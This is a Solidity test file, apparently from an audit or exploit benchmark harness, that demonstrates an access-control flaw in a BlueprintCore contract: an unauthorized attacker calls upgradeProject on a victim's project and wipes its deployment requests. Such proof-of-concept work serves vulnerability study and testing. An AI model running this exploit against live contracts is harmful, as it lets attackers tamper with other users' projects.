// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../src/BlueprintCore.sol";

contract Exploit_153_L01_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF01);
    address internal attacker = address(0xCAFE01);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234567890));
        string memory prop = "base64ProposalData";
        string memory url = "https://app.crestal.network";

        // Victim creates a project and an active deployment request
        vm.prank(victim);
        bytes32 reqId = blueprint.createProjectIDAndDeploymentRequest(pid, prop, url);
        assertTrue(reqId != bytes32(0), "victim request not created");

        (, , bytes32[] memory beforeList) = blueprint.getProjectInfo(pid);
        assertEq(beforeList.length, 1, "precondition: deployment list should have 1");

        // Attacker (unauthorized) resets the victim's project state
        bytes memory data = abi.encodeWithSelector(BlueprintCore.upgradeProject.selector, pid);
        bool ok = _bypass("attackerResetsProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject did not succeed for attacker");

        (, , bytes32[] memory afterList) = blueprint.getProjectInfo(pid);
        assertEq(afterList.length, 0, "deployment request was not cleared");

        // State reset lets a new deployment request be created on the same project
        vm.prank(victim);
        bytes32 newReq = blueprint.createProjectIDAndDeploymentRequest(pid, "newProposal", url);
        assertTrue(newReq != bytes32(0), "reset did not allow fresh deployment request");
    }
}
